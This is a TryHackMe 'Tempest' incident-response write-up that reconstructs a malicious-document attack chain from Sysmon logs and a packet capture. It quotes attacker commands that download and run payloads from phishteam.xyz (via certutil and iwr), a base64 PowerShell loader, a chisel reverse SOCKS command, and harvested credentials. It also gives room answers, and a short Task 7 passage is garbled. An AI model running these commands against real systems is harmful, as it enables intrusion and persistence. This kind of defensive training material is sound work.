# Tempest

# Task 1: Introduction

## 1. Scenario & Role
- Room: Tempest (Premium DFIR Challenge Room ~120 min).
- Objective: Conduct an end-to-end Incident Response (IR) investigation on a workstation (Tempest) affected by a full attack chain, analyzing both endpoint and network artefacts.
- Mindset Shift: Unlike alert triage rooms where you mostly filter pre-ingested SIEM alerts, here you act as an Incident Responder correlating host telemetry and packet/network captures to reconstruct initial access, execution, persistence, lateral movement/C2, and impact.

## 2. Prerequisites & Core Tooling
- Recommended Rooms: Windows Event Logs, Sysmon, Wireshark: Packet Operations, and Brim.
  - What You Will Likely Correlate: Endpoint logs: Windows Event Logs (e.g., 4624, 4688, 4698, 4720) and Sysmon (e.g., 1 Process Creation, 3 Network Connection, 11 FileCreate, 22 DNS Query).
  - Network captures: PCAP inspection in Wireshark and/or indexed Zeek/Suricata flows in Brim (DNS queries, HTTP/HTTPS metadata, beaconing intervals, JA3/SNI, transferred files).

## 3. Lab Deployment & Connection Checklist
1. Click Join Room (if not already joined), then click Start Lab Machine in the upper-right area of the task.
2. Wait ~1 minute for initialization and the assigned MACHINE_IP.
3. Open the VM via RDP (or use Show Split View if the split-screen pane is hidden).
4. Log in with:
  - Username: user
  - Password: Investigatem3!
5. Mark the confirmation question ("I have successfully connected to the Lab Machine.") once you have a live desktop session.

## Extra SOC / DFIR & Oral Assessment Notes

### Practical First 3 Minutes on a DFIR Workstation
- Inventory the artefacts first: Check Desktop, Documents, Downloads, Event Viewer / exported .evtx files, Sysmon logs, and any .pcap / Brim datasets before jumping into random searches.
- Anchor your timeline in UTC vs. local time: Always verify timezone offsets across endpoint logs and PCAPs so your attack chain stays chronological.
- Pivot cleanly between layers: Start with a high-signal anchor (suspicious binary, DNS query, or external IP), then cross-check host → network (Sysmon 3/22 ↔ PCAP/Brim) and network → host (C2 IP/domain ↔ 4688/Sysmon 1 parent-child chain).

### Quick Anchor
- Endpoint + Network Correlation: In Tempest, you don’t look at just a single source; you link host telemetry (what was launched and under which process) with network artifacts (which domain/IP was contacted and what data was transmitted) to establish the entire attack chain.

### Oral Assessment Ready Answer (English)
"In Tempest, I approach the investigation as an Incident Responder rather than just a triage analyst. After deploying the Windows lab over RDP, I verify the available endpoint and network artefacts, align timestamps, and correlate host-based telemetry such as Windows Event Logs and Sysmon with network captures in tools like Wireshark or Brim to reconstruct the full attack chain from initial access to post-exploitation."

# Task 2: Preparation Log Analysis & Event Correlation

## 1. Log Analysis
- Definition: The process of interpreting events recorded by systems, applications, and network devices to detect security threats, software bugs, performance degradation, or operational risks.
- Audit Trail Value: Log files preserve an automated record of activity such as authentication attempts, system messages, and network traffic each anchored by a timestamp so investigators can establish chronological order.

## 2. Event Correlation
- Definition: Identifying meaningful relationships across multiple distinct log sources (e.g., application, endpoint, and network telemetry) and linking co-existing artefacts into one coherent narrative.
  - Classic Example (Sysmon Event ID 3 + Firewall Logs): Firewall logs provide the perimeter/network verdict: source/destination IP, source/destination port, protocol, and action taken (allowed vs. blocked).
  - Sysmon Event ID 3 (Network Connection) provides host execution context: which executable/process initiated the connection and under which user account.
  - Shared Pivot Fields Used to Join Artefacts: Source and Destination IP
  - Source and Destination Port
  - Action Taken
  - Protocol
  - Process Name
  - User Account
  - Machine Name

## Practical SOC / DFIR Tips & Oral Assessment Prep
- Join on the strongest discriminator first: IPs and ports can be reused or NAT'd, so pair Source IP + Destination IP + Destination Port with a tight timestamp window before declaring two events part of the same session.
- Watch for coverage gaps: A firewall allow without a matching Sysmon 3 (or vice versa) can reveal blind spots, unmonitored hosts, or filtered ingestion pipelines.
- Quick anchor: Log analysis tells you what happened in a single location; event correlation pieces things together (e.g., a firewall "allow" event + a Sysmon Event ID 3 process) to prove which process and which user established the connection.
- Oral Assessment Ready Answer (English):
- "Log analysis alone tells you what happened inside a single source, whereas event correlation links related artefacts across sources to prove intent and scope. For example, pairing a firewall log showing an allowed outbound connection to an external IP with Sysmon Event ID 3 and pivoting on shared fields like IP, port, process name, user account, and timestamp confirms which binary initiated the traffic rather than leaving it as an isolated network hit."

# Task 3: Preparation = Tools and Artifacts

## 1. Incident Artefacts & Hash Verification (Chain of Custody)
Before analyzing any evidence, responders record cryptographic hashes (SHA256) to establish integrity and chain of custody ensuring files were not altered in transit or tampered with during triage.
- Artefact Directory: C:\Users\user\Desktop\Incident Files\
  - capture.pcapng (~17.5 MB) Network packet capture
  - sysmon.evtx (~3.2 MB) Sysmon telemetry log
  - windows.evtx (~1.1 MB) Windows Event Log
- PowerShell Hash Commands: PowerShell
- cd '.\Desktop\Incident Files\'
- Get-FileHash -Algorithm SHA256 .\capture.pcapng
- Get-FileHash -Algorithm SHA256 .\sysmon.evtx
- Get-FileHash -Algorithm SHA256 .\windows.evtx
- Sample Output (from prompt):
  - capture.pcapng: CB3A1E6ACFB246F256FBFEFDB6F494941AA30A5A7C3F5258C3E63CFA27A23DC6
  - sysmon.evtx and windows.evtx: run Get-FileHash -Algorithm SHA256 on each file in your lab VM to pull the exact hashes for the remaining two questions.

## 2. Toolset Overview
- Endpoint Log Analysis: EvtxECmd (Eric Zimmerman / EZTools)
  - Timeline Explorer (Eric Zimmerman / EZTools)
  - SysmonView
  - Event Viewer
  - Network Log Analysis: Wireshark
  - Brim

## 3. Parsing & Navigating EVTX Logs: EvtxECmd + Timeline Explorer
Raw .evtx files are fast to archive, but slow to filter across large timelines. Converting them to CSV lets you sort, group, and filter cleanly.
- Parse sysmon.evtx to CSV: PowerShell
- cd C:\Tools\EvtxECmd
- .\EvtxECmd.exe -f 'C:\Users\user\Desktop\Incident Files\sysmon.evtx' --csv 'C:\Users\user\Desktop\Incident Files' --csvf sysmon.csv
- Parse windows.evtx to CSV: PowerShell
- .\EvtxECmd.exe -f 'C:\Users\user\Desktop\Incident Files\windows.evtx' --csv 'C:\Users\user\Desktop\Incident Files' --csvf windows.csv
- What the EvtxECmd output tells you right away:
  - 2,559 total records, 0 errors, 0 dropped events (latest timestamp 2022-06-20 17:30:35).
  - Event distribution highlights: 11 FileCreate (1,024), 13 Registry Value Set (869), 1 Process Creation (238), 12 Registry Object (186), 22 DNS Query (136), 3 Network Connection (92), 15 FileCreateStreamHash (6), 8 CreateRemoteThread (3), 5 ProcessTerminate (3), 2 FileCreateTime (2).
- Open in Timeline Explorer:
  - File → Open → select sysmon.csv (or windows.csv).
  - Use column header filters for targeted values and the top-right search box for unique strings across columns.

## 4. Visual Process Mapping: SysmonView
1. Workflow: Export the .evtx log to XML via Event Viewer first.
  1. In SysmonView, go to File → Import Sysmon Event Logs and load the XML.
  2. Use the left sidebar search to filter a specific process, then select the image path and session GUID to inspect the correlated event tree (for example, summarizing explorer.exe activity).

## Answer the questions below:
What is the SHA256 hash of the capture.pcapng file?
**Answer:** `CB3A1E6ACFB246F256FBFEFDB6F494941AA30A5A7C3F5258C3E63CFA27A23DC6`

<img width="1092" height="648" alt="capture hash" src="https://github.com/user-attachments/assets/388fb541-c973-4484-b5f7-3b2a8b04059b" />

---

What is the SHA256 hash of the sysmon.evtx file?
**Answer:** `665DC3519C2C235188201B5A8594FEA205C3BCBC75193363B87D2837ACA3C91F`

<img width="1084" height="184" alt="sysmon hash" src="https://github.com/user-attachments/assets/ba50c7b8-3bb9-4634-a3ef-5e2906820ce9" />

---

What is the SHA256 hash of the windows.evtx file?
**Answer:** `D0279D5292BC5B25595115032820C978838678F4333B725998CFE9253E186D60`

<img width="1091" height="182" alt="windows hash" src="https://github.com/user-attachments/assets/527863f0-3a25-4b41-ad54-60ae5d515d4e" />

---

## Real-World SOC / DFIR Tips & Oral Assessment Prep
- Don't ignore the Warning: Administrator privileges not found! note: In lab environments it's often benign, but in live IR, missing elevation can block access to protected paths or maps always verify whether output counts or maps were affected.
- Check Earliest timestamp anomalies: Seeing 1601-01-01 in EvtxECmd metadata is a classic Windows FILETIME zero/epoch artifact, not a real 17th-century event; always anchor your actual timeline to the real bounds (2022-06-20).
- Prioritize high-signal Sysmon IDs first: With 1,024 FileCreate (11) and 869 Registry (13) events, start your hunt with Process Creation (1), Network Connection (3), DNS (22), and CreateRemoteThread (8) before diving into noisy file/registry writes.
- Quick anchor:
- "Before analyzing the Tempest artefacts, I hash capture.pcapng, sysmon.evtx, and windows.evtx with SHA256 to preserve integrity. For endpoint triage, I parse the EVTX logs into CSV using EvtxECmd so I can filter and correlate large volumes in Timeline Explorer focusing first on high-signal Sysmon IDs like 1, 3, 8, and 22 while using Event Viewer plus SysmonView XML imports when I need a visual process-session map."

# Task 4: Initial Access = Malicious Document

## 1. Incident Context & SOC Handoff
- Severity: CRITICAL (confirmed by SOC triage).
- Initial Access Vector: A malicious .doc file downloaded through chrome.exe, which then spawned a command chain for code execution.
- Primary Data Source: Sysmon (sysmon.evtx / parsed sysmon.csv).

## 2. Investigation Guide & Pivot Strategy
- Start in Timeline Explorer (using sysmon.csv) or SysmonView (after XML export).
- Anchor on WinWord.exe: Look for Sysmon Event ID 1 (Process Creation) where Microsoft Word is the process or parent process.
- Follow the process tree via GUIDs/PIDs: Correlate ProcessId / ParentProcessId (and ProcessGuid / ParentProcessGuid when PIDs are reused) from WINWORD.exe into child shells (cmd.exe, powershell.exe, mshta.exe, wscript.exe, etc.).
- Pivot to DNS (Event ID 22): Once you identify the suspicious domain referenced in the document or child command line, match its timestamp window against Sysmon DNS queries to retrieve the resolved IPv4 address.
- Inspect payload arguments: Look closely at CommandLine fields for obfuscation especially Base64-encoded strings (-enc / -EncodedCommand or FromBase64String).

## Step-by-Step Guide to Answering the Task 4 Questions (In Your Lab)

The user of this machine was compromised by a malicious document. What is the file name of the document?
1. Malicious .doc filename: Filter sysmon.csv for chrome.exe or WINWORD.exe command lines / Event ID 11 (FileCreate) in Downloads or Temp to locate the .doc file name.
- **Answer:** `free_magicules.doc`

<img width="1388" height="828" alt="file malicious " src="https://github.com/user-attachments/assets/23ba3b38-2b0c-4cb5-83f9-c269f284abb5" />


---

What is the name of the compromised user and machine?
1. Compromised user and machine (username-machine name): Check User / Computer (or host.name) on the WINWORD.exe / child Event ID 1 records and format strictly as username-machinename.
- **Answer:** `benimaru-TEMPEST`

<img width="1379" height="876" alt="benimaru tempest" src="https://github.com/user-attachments/assets/37044ed6-ed81-443d-8bd8-09d5cbe0ed32" />


---

What is the PID of the Microsoft Word process that opened the malicious document?
1. PID of free_magicules.doc: Filter free_magicules.doc where Image ends with WINWORD.exe and copy its ProcessId.
- **Answer:** `496`

<img width="1384" height="765" alt="proces ID Microsoft" src="https://github.com/user-attachments/assets/fac350ea-2e8c-4b33-b68c-2db260908fe5" />


---

Based on Sysmon logs, what is the IPv4 address resolved by the malicious domain used in the previous question?
1. Resolved IPv4 address (Sysmon Event ID 22): Extract the malicious domain from the Word/child activity, filter Event ID 22 for that query name, and copy the returned IPv4 address (DestinationIp / QueryResults).
2. **Answer:** `167.71.199.191`
3. First I found the URL : `phishteam.xyz`
and after that I filter with this domain and I check on VirusTotal is malicious one and I found the answer!

<img width="1381" height="778" alt="phishteam xyz" src="https://github.com/user-attachments/assets/5ad55f4c-e35b-4272-aa35-6282a1c45861" />

---

<img width="1390" height="843" alt="IP phishteam" src="https://github.com/user-attachments/assets/d9021e58-ccee-4a09-8b98-0d5dd013ecf4" />



What is the base64 encoded string in the malicious payload executed by the document?
1. Base64-encoded string: Inspect the CommandLine of the spawned script/loader (or Event ID 1 / 11 artifacts) for the Base64 payload segment.
2. I just type in filter base64
3. **Answer:** ```JGFwcD1bRW52aXJvbm1lbnRdOjpHZXRGb2xkZXJQYXRoKCdBcHBsaWNhdGlvbkRhdGEnKTtjZCAiJGFwcFxNaWNyb3NvZnRcV2luZG93c1xTdGFydCBNZW51XFByb2dyYW1zXFN0YXJ0dXAiOyBpd3IgaHR0cDovL3BoaXNodGVhbS54eXovMDJkY2YwNy91cGRhdGUuemlwIC1vdXRmaWxlIHVwZGF0ZS56aXA7IEV4cGFuZC1BcmNoaXZlIC5cdXBkYXRlLnppcCAtRGVzdGluYXRpb25QYXRoIC47IHJtIHVwZGF0ZS56aXA7Cg==```

<img width="1404" height="835" alt="base64 code " src="https://github.com/user-attachments/assets/92104817-74db-4e57-8934-064bf729bba8" />

---

Extra you can put the base64 code in CyberChef.org to see what actualy is the meaning :

<img width="1404" height="835" alt="base64 code " src="https://github.com/user-attachments/assets/372e5857-e0aa-4aad-b877-f1c59af249ac" />

---

What is the CVE number of the exploit used by the attacker to achieve a remote code execution?
1. CVE number (XXXX-XXXXX): Match the malicious document's exploitation behavior (RCE chain triggered from Word / office document) against known CVEs and always verify the exact room answer against the artifact details in your VM.
2. **Answer:** `2022-30190`
3. I coppied the decoded command from CyberChef and ask ChatGPT and he gave me the answer!

## Practical SOC / DFIR Tips & Oral Assessment Prep
- Prefer Guid over PID when correlating long chains: Windows PIDs can be recycled during an incident; ProcessGuid and ParentProcessGuid keep parent-child joins unambiguous.
- Check Event ID 11 (FileCreate) alongside Event ID 1: Office macros and template injections frequently drop staging scripts, .lnk files, or .hta payloads right before the first suspicious command line.
- Decode carefully don't mutate evidence: Copy the raw Base64 string for your report/answers first, then decode in an isolated analysis environment (e.g., CyberChef) to read the inner command.
- Quick anchor: In Task 4 you don't just see "there is Word" you follow the chain chrome.exe → .doc → WINWORD.exe (PID/GUID) → child process with Base64 → Sysmon 22 (DNS IPv4) to prove Initial Access and Execution.
- Oral Assessment Ready Answer (English):
- "For Task 4, I pivot into the parsed Sysmon dataset in Timeline Explorer and anchor on Event ID 1 for WINWORD.exe after the .doc download via chrome.exe. From there, I follow ParentProcessId and GUIDs into spawned child processes to extract any Base64-encoded payload, correlate the referenced domain against Sysmon Event ID 22 for the resolved IPv4 address, and tie the behavior back to the relevant RCE CVE.

# Task 5: Initial Access = Stage 2 Execution

## 1. What Is Happening in Stage 2?
In Task 4, the malicious document triggered a decoded Base64 PowerShell command that downloaded update.zip from http://phishteam.xyz/02dcf07/update.zip, extracted it into the user's Startup folder (%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup), and deleted the archive.
Now, in Stage 2, we pivot from initial access into persistence, payload execution, and Command & Control (C2):
- Because the file was dropped in the Startup folder, Windows automatically executes it when the user logs in.
- On Windows, anything launched via the Startup folder during user logon appears with explorer.exe as its Parent Process (ParentImage).
- Primary Data Source: Sysmon (sysmon.csv in Timeline Explorer).

## Step-by-Step Guide to Answering Every Task 5 Question

### Question 1:
The malicious execution of the payload wrote a file on the system. What is the full target path of the payload?
Full target path of the written payload
- From previous task in cyberchef we saw it the decoded payload and inside was the $app\Microsoft\Windows\Start Menu\Programs\Startup
- when we search the right full path example ask chatGPT and you will have the right full path
- change the username type benimaru
- Look for: A TargetFilename inside the user's Startup directory:
- C:\Users\<username>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
- **Answer:** `C:\Users\benimaru\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup`

<img width="1903" height="652" alt="path in cybercf copy " src="https://github.com/user-attachments/assets/6d9d6a3b-c253-46ef-9b78-2dcf537e4d22" />

---

### Question 2:
The implanted payload executes once the user logs into the machine. What is the executed command upon a successful login of the compromised user?
Format: Remove the double quotes from the log.
Executed command upon successful login of the compromised user
- Filter: phishteam.xyz
- Format tip: Copy the exact CommandLine column value, and remove any double quotes (") as instructed by the room.
- **Answer:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -w hidden -noni certutil -urlcache -split -f 'http://phishteam.xyz/02dcf07/first.exe' C:\Users\Public\Downloads\first.exe; C:\Users\Public\Downloads\first.exe`

<img width="1401" height="904" alt="full path after login" src="https://github.com/user-attachments/assets/92f743f0-f477-4173-8213-f3599076d541" />

---

### Question 3:
Based on Sysmon logs, what is the SHA256 hash of the malicious binary downloaded for stage 2 execution?
SHA256 hash of the malicious binary downloaded for Stage 2
- Where to find it: Filter phishteam.xyz and find the Download Info the payload filename). first.exe
- Look for: The Hashes column (in Timeline Explorer it is often inside Payload Data or a dedicated Hashes column, formatted as SHA256=...). Copy only the 64-character SHA256 hex string after SHA256=.
- **Answer:** `CE278CA242AA2023A4FE04067B0A32FBD3CA1599746C160949868FFC7FC3D7D8`

<img width="1379" height="903" alt="SHA256 " src="https://github.com/user-attachments/assets/555d6e07-33db-49be-bcb5-586b0d08ca97" />

---

### Question 4:
The stage 2 payload downloaded establishes a connection to a c2 server. What is the domain and port used by the attacker?
Format: domain:port
C2 domain and port used by the attacker (domain:port)
- Filter: first.exe and find the downladed payload and you will see resolvecyber.xyz
- after that copy the IP from the same domain 167.71.222.162
- and open wireshark open capture pcap file inside Incident Files on Desktop filter the same IP and you will see the destination port (DestinationPort) and external IP it connected to.
- Format tip: Combine them strictly as domain:port.
- **Answer:** `resolvecyber.xyz:80`

<img width="1394" height="912" alt="resolvecyber xyz" src="https://github.com/user-attachments/assets/87e976b2-c2a0-4e6b-8122-eb341cebb290" />


---

<img width="1399" height="857" alt="ip from malicious domain " src="https://github.com/user-attachments/assets/bf38fa68-70ab-4902-a92d-9da0e144ff6a" />


---

<img width="1373" height="878" alt="port 80 " src="https://github.com/user-attachments/assets/b7ddebd8-2f76-42c6-8614-2a8ec471a0aa" />

---

## Real-World SOC / DFIR Tips & Extra Context
- Why explorer.exe as a parent is a classic Startup indicator: When you investigate persistence via the Startup folder (MITRE ATT&CK T1547.001), you will almost never see WINWORD.exe or powershell.exe launch the final beacon directly. You have to bridge the gap from FileCreate (Event ID 11) → user logon → explorer.exe spawning the binary (Event ID 1).
- Use Hashes from Sysmon Event ID 1 for fast CTI enrichment: In a real SOC, the very first thing you do with that Stage 2 SHA256 hash is pivot to VirusTotal, MalwareBazaar, or your EDR's threat-intel feed to see if the binary is a known C2 implant (like Sliver, Cobalt Strike, Havoc, or a custom loader) and check for other infected hosts across the environment.
- Quick anchor: In Task 5, you combine three key Sysmon events in sequence: 11 (FileCreate) shows where the file was written in the Startup folder; 1 (Process Creation, with explorer.exe as the parent) provides the command and the SHA256 hash; and 22 (DNS) + 3 (Network) reveal the C2.
- Oral Assessment Ready Answer (English):
- "In Stage 2, the attacker achieves persistence using the Windows Startup folder (MITRE T1547.001). Because Startup items launch under explorer.exe during logon, I pivot from Sysmon Event ID 11 (FileCreate) to confirm the exact payload path, then filter Event ID 1 where ParentImage is explorer.exe to extract the executed command line and SHA256 hash. Finally, I correlate the binary's ProcessGuid with Sysmon Event ID 22 and Event ID 3 to identify the outbound C2 domain and port."

---

# Task 6: Initial Access = Malicious Document Traffic

## 1. Shift from Host Telemetry to Packet Analysis
Up to Task 5, your evidence came primarily from Sysmon (process trees, Startup file creation, DNS queries, and socket metadata). In Task 6, you pivot to capture.pcapng using Brim (indexed Zeek/Suricata logs for fast hunting) and Wireshark (raw packet inspection and stream reassembly) to inspect the actual wire traffic of both:
- Stage 1 / Initial Payload Fetch: The domain and IP invoked by the malicious document / PowerShell loader.
- Stage 2 / C2 Channel: The second domain, IP, and port used by the implanted binary.

## 2. Hunting Workflow in Brim & Wireshark
- Start in Brim: Filter HTTP transactions for the initial domain: Plaintext
  - _path=="http" "<initial_malicious_domain>"
  - Pivot to HTTP, DNS, and connection logs for the Stage 2 C2 domain/IP (_path=="http", dns, or conn filtered by id.resp_h / host).
  - Check uid values so you can jump from a suspicious HTTP request straight to its underlying connection or follow the TCP stream in Wireshark.
  - Confirm in Wireshark: Filter by ip.addr == <IP> or http.request, then Follow → HTTP Stream (or TCP Stream) to inspect full headers, query strings, POST bodies, and responses without truncation.

## Step-by-Step Guide to Answering Every Task 6 Question
What is the URL of the malicious payload embedded in the document? Format: full URL, including http://
1. Full URL of the malicious payload embedded in the document (http://...):
  - First open Brim and open capture pcap file in and search for the _path=="http" "phishteam.xyz”
  - You will see the html document
  - copy the full path
  - **Answer:** `http://phishteam.xyz/02dcf07/index.html`

<img width="1370" height="824" alt="index html" src="https://github.com/user-attachments/assets/7903c41d-473c-432a-9068-3389a4a67eee" />

---

What is the encoding used by the attacker on the c2 connection?
1. Encoding used by the attacker on the C2 connection:
  - First we filter the domain who is connected in previos question we saw that is **resolvecyber.xyz**
  - Filter : _path=="http" "resolvecyber.xyz”
  - click on the some link and copy uri go in CyberChef decode the code and you will se that is base64 !
  - **Answer:** `base64`

<img width="1907" height="808" alt="base64 resolver " src="https://github.com/user-attachments/assets/7edf2c7e-3173-4e21-a511-b8fe21ed2fe2" />

---

The malicious c2 binary sends a payload using a parameter that contains the executed command results. What is the parameter used by the binary?
1. Parameter used by the C2 binary to send command results:
  - We saw it in previos question in uri when we copied uri and put it in CyberChef we saw it that is the q and the same before you copied the uri path you will see q inside the uri !!!
  - **Answer:** `q`

<img width="1380" height="868" alt="q in brim " src="https://github.com/user-attachments/assets/6a8878f4-5a85-494d-a74d-845251667e6d" />

---

<img width="1905" height="655" alt="q in cyber " src="https://github.com/user-attachments/assets/bd4abe8b-2e5f-4d18-b88f-2025d691dee7" />


The malicious c2 binary connects to a specific URL to get the command to be executed. What is the URL used by the binary?
1. URL used by the C2 binary to fetch commands:
  - you will see everywhere in field one specific URL /9ab62b5
  - **Answer:** `/9ab62b5`

<img width="1365" height="809" alt="encode " src="https://github.com/user-attachments/assets/19050c6d-af06-4e3b-a116-a5554fcfaeb1" />

---

What is the HTTP method used by the binary?
1. HTTP method used by the binary:
  - Check the request line (GET, POST, etc.) for the C2 polling/exfil transactions in Brim's method column or Wireshark's HTTP dissector.
  - **Answer:** `GET`

<img width="1365" height="809" alt="get method" src="https://github.com/user-attachments/assets/2e60ef17-62da-4390-b5de-98d138cd6da8" />

---

Based on the user agent, what programming language was used by the attacker to compile the binary?
Format: Answer in lowercase
1. Programming language inferred from the User-Agent (lowercase):
  - Check the User-Agent header on the C2 traffic in Brim/Wireshark. Default HTTP client libraries often leak the language or runtime (for example, Go's Go-http-client, Python's python-requests/urllib, Rust, etc.). Format your answer in lowercase.
  - In this case nim
  - **Answer:** `nim`

<img width="1370" height="871" alt="nim " src="https://github.com/user-attachments/assets/ff5318a8-609c-429b-bd7f-a090836f5956" />

---

## Real-World SOC / DFIR Tips & Extra Context
- Don't trust User-Agent blindly, but do use it as a lead: Attackers can spoof User-Agent strings to mimic browsers or legitimate updaters, so treat a language fingerprint (like Go-http-client) as a hypothesis to corroborate with binary strings, TLS/JA3 traits, or HTTP header ordering—never as standalone proof in a DFIR report.
- Watch for beaconing cadence & URI entropy: In Brim, sort conn or http logs by destination IP and inspect ts deltas and orig_bytes / resp_bytes. Consistent intervals plus high-entropy URIs or bodies are classic C2 markers even when TLS hides payloads.
- Defang indicators when writing notes outside the lab: In your Notion/GitHub write-ups, defang live IOCs (hxxp://, [.]) so nobody accidentally clicks or queries them, while keeping the exact format requested by the TryHackMe answer box.
- Quick anchor:
- "In Task 6, I correlate the Stage 1 and Stage 2 domains and IPs from Sysmon against capture.pcapng. I start in Brim with _path==\"http\" filters to spot anomalous URIs, methods, and User-Agent strings, then pivot into Wireshark to follow the HTTP/TCP streams and confirm the exact payload URL, C2 tasking URL, exfiltration parameter, encoding scheme, and lowercase language indicator."

# Task 7: Discovery = Internal Reconnaissance

## 1. What Changes in Task 7?
In Task 6, you mapped the C2 transport mechanics (URLs, HTTP method, User-Agent, and encoding). In Task 7, you read inside the decoded C2 traffic and cross-check it against Sysmon to reconstruct post-exploitation Discovery, Credential Access, Command & Control tunneling (reverse SOCKS proxy), and Lateral Movement / Authentication.
- Primary Data Sources: Packet Capture (capture.pcapng in Brim/Wireshark) + Sysmon (sysmon.csv in Timeline Explorer).
- Brim Pivot Query (from the room cheatsheet): Plaintext
- _path=="http" "<replace domain>" id.resp_p==<replace port> | cut ts, host, id.resp_p, uri | sort ts

## Step-by-Step Guide to Answering Every Task 7 Question
The attacker was able to discover a sensitive file inside the machine of the user. What is the password discovered on the aforementioned file?
1. Password discovered in the sensitive file:
  - Decode the C2 request/response payloads from the HTTP stream (using the encoding scheme you identified in Task 6).
  - Look for host enumeration commands reading files (type, Get-Content, cat, findstr, dir) especially credentials files, configs, notes, or scripts and copy the password value found inside the output.
  - First filter in Brim : _path=="http" "resolvecyber.xyz" id.resp_p==80 | cut ts, host, id.resp_p, uri | sort ts
  - And then copy all the uri paths in CyberChef and you will find the answer and password who is discovered
  - In this base64 code I found it :
    ```Y2F0IEM6XFVzZXJzXEJlbmltYXJ1XERlc2t0b3BcYXV0b21hdGlvbi5wczEgLSAkdXNlciA9ICJURU1QRVNUXGJlbmltYXJ1Ig0KJHBhc3MgPSAiaW5mZXJub3RlbXBlc3QiDQoNCiRzZWN1cmVQYXNzd29yZCA9IENvbnZlcnRUby1TZWN1cmVTdHJpbmcgJHBhc3MgLUFzUGxhaW5UZXh0IC1Gb3JjZTsNCiRjcmVkZW50aWFsID0gTmV3LU9iamVjdCBTeXN0ZW0uTWFuYWdlbWVudC5BdXRvbWF0aW9uLlBTQ3JlZGVudGlhbCAkdXNlciwgJHNlY3VyZVBhc3N3b3JkDQoNCiMjIFRPRE86IEF1dG9tYXRlIGVhc3kgdGFza3MgdG8gaGFjayB3b3JraW5nIGhvdXJzDQo=```
  
  - **Answer:** `infernotempest`

<img width="1387" height="866" alt="base64 found pass" src="https://github.com/user-attachments/assets/ca7ea4f3-79e6-4857-a0d5-194e776ec35a" />

---

The attacker then enumerated the list of listening ports inside the machine. What is the listening port that could provide a remote shell inside the machine?
1. Listening port that could provide a remote shell:
- Check the output of network/port enumeration commands in the decoded C2 traffic (such as netstat -ano, Get-NetTCPConnection, or ss).
- From previous decoded base64 you will found the attacker use nestat netstat -ano
- Decoding C2 Output & Identifying Listening Ports (Remote Shell)
1. Decode the Base64 string in PowerShell ISE PowerShell
2. Extract the Base64-encoded string from the C2 traffic (via Brim or Wireshark) and decode it using:
3. $EncodedText = "<base64_string>"
4. $DecodedText = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($EncodedText))
5. $DecodedText
6. Analyze the netstat -ano -p tcp output
7. Review the LISTENING TCP ports returned on the compromised Windows host:
  - 135 RPC (standard Windows service)
  - 445 SMB (file sharing)
  - 5040 Connected Devices Platform
  - 5357 WSDAPI (Web Services for Devices)
  - 5985 WinRM (Windows Remote Management / HTTP) ← Target remote-shell port
  - 5986 HTTPS
  - 7680 Delivery Optimization (Windows Update)
  - 47001 WinRM (internal Windows HTTP.sys port)
  - Dynamic/ephemeral RPC ports
Why Port 5985?
- Port 5985 is the default WinRM (HTTP) port on Windows, which enables PowerShell Remoting / remote shell access (using tools such as Enter-PSSession or evil-winrm) from Kali.
 for WinRM, 22 for SSH, or an unusual listener if present), and verify against the room's context.- Answer: 5985 for WinRM, 22 for SSH, or an unusual listener if present), and verify against the room's context.- Answer: 5985

The attacker then established a reverse socks proxy to access the internal services hosted inside the machine. What is the command executed by the attacker to establish the connection?
1. Command executed to establish the reverse SOCKS proxy (no double quotes):
  - Open again Timeline Explorer filter socks and you will find the command executed in Executable Info:
  - **Answer:** `C:\Users\benimaru\Downloads\ch.exe client 167.71.199.191:8080 R:socks`

<img width="1378" height="599" alt="socks" src="https://github.com/user-attachments/assets/8046cbb6-f674-48f1-9da5-c3eb2e54cdc6" />

---

What is the SHA256 hash of the binary used by the attacker to establish the reverse socks proxy connection?
1. SHA256 hash of the reverse SOCKS proxy binary:
  - In the same line from previos question scroll find the Payload with hashes double c;lick and you will see SHA256 !
  - **Answer:** `8A99353662CCAE117D2BB22EFD8C43D7169060450BE413AF763E8AD7522D2451`

<img width="1390" height="582" alt="sha 256 socks" src="https://github.com/user-attachments/assets/fc5d0ee1-0ee0-4ea9-b9a6-07468319d9d7" />

---

What is the name of the tool used by the attacker based on the SHA256 hash? Provide the answer in lowercase.
1. Tool name based on the SHA256 hash (lowercase):
  - From previous question grab the SHA256 hash and put in VirusTotal you will see in Details the name of the tool
  - **Answer:** `chisel`

<img width="1877" height="774" alt="chisel for lateral movment " src="https://github.com/user-attachments/assets/4993f464-ceec-42a7-93c8-21a05c346a20" />

---

**Chisel** is a fast, open-source TCP/UDP tunneling tool written in Go, used to bypass firewalls and establish reverse SOCKS proxies or port forwards over HTTP/WebSockets (secured via SSH encryption).
- How it works: It uses a client-server model. In an attack chain like Tempest, the attacker runs the Chisel server on their own machine and drops the Chisel client on the compromised Windows host to connect back outbound.
- Why attackers use it: It tunnels internal traffic (like WinRM 5985, RDP, or SMB) through a single outbound HTTP/WebSocket connection, making it easy to blend in with normal web traffic and evade strict inbound firewall rules.
- SOC/DFIR indicator: Look for single-binary Go executables spawned with flags like client, R:socks, or an external IP:port in Sysmon Event ID 1.

The attacker then used the harvested credentials from the machine. Based on the succeeding process after the execution of the socks proxy, what service did the attacker use to authenticate?
1. Service used to authenticate after the SOCKS proxy (lowercase):
- Port 5985 in the netstat output indicates that WinRM is open, while the wsmprovhost.exe -Embedding process in sysmon.csv appearing immediately after chisel confirms that the attacker successfully logged in via WinRM and executed the following commands: whoami /priv, spf.exe, and final.exe.
- Take a look at the screenshot from Timeline Explorer (sysmon.csv):
C:\Windows\system32\wsmprovhost.exe -Embedding Windows launches this process when someone logs in via WinRM (PowerShell Remoting / evil-winrm).
- answer formated in lower case
- **Answer:** `winrm`

<img width="1389" height="722" alt="winrm" src="https://github.com/user-attachments/assets/fdcdbdf9-cfac-46a3-abd8-9fff2efd6f11" />

---

Immediately below it (as commands within that WinRM session), the entire attack is visible:
powershell.exe whoami /priv = checking privileges.
powershell.exe iwr http://phishteam.xyz/02dcf07/spf.exe -o... = downloading spf.exe.
powershell.exe iwr http://phishteam.xyz/02dcf07/final.exe ... = downloading final.exe.
"C:\Users\benimaru\Downloads\spf.exe" -c C:\ProgramData\final.exe = executing spf.exe with final.exe.
Another wsmprovhost.exe -Embedding session follows, along with whoami.exe and whoami.exe /all.

## Practical SOC / DFIR Tips & Oral Assessment Prep
1. Sort C2 HTTP traffic chronologically and inspect payloads:
